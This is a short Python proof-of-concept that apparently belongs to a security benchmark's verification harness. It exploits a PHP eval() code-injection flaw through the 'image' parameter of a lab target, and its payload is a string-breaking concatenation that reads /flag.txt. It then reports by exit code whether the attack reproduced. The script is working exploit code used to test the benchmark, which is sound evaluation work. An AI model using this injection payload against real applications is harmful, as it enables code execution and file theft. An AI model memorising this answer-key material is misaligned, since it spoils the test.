"""Single-target three-state PoC: PHP code injection via eval() (CWE-95/CWE-94).

Route ``GET /index.php`` passes the ``image`` request parameter (the ``default`` switch branch
returns it unchanged) into ``eval("echo '<img src=\\"$imageName\\">';")``. The value is spliced
into the evaluated PHP source, so a value that closes the string literal injects PHP. This PoC uses
string concatenation to read ``/flag.txt`` into the echoed output; the run's fresh flag then appears
in the response.

Contract (``ares.eval.blue.compose.ComposeOracleExecutor._script``): ``argv[1]`` is the run's
loopback edge URL; ``ARES_RUN_FLAG`` holds the fresh per-run flag. Verdict is the last stdout
line + matching exit code (reproduced 0, not_reproduced 1, inconclusive 2); the flag value is
never printed. XBEN-053 rule: a non-2xx response with no exploit effect is not_reproduced, not
inconclusive; only a connection failure is inconclusive.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# eval sees: echo '<img src="' . file_get_contents('/flag.txt') . '">';
PAYLOAD = "'.file_get_contents('/flag.txt').'"

url = base + "/index.php?image=" + urllib.parse.quote(PAYLOAD, safe="")
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:  # a 4xx/5xx rejection still carries a body to score
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001 - a connection failure is the only inconclusive case
    print("inconclusive")
    sys.exit(2)

if flag in body:  # the injected PHP concatenated the flag file into the echoed output
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
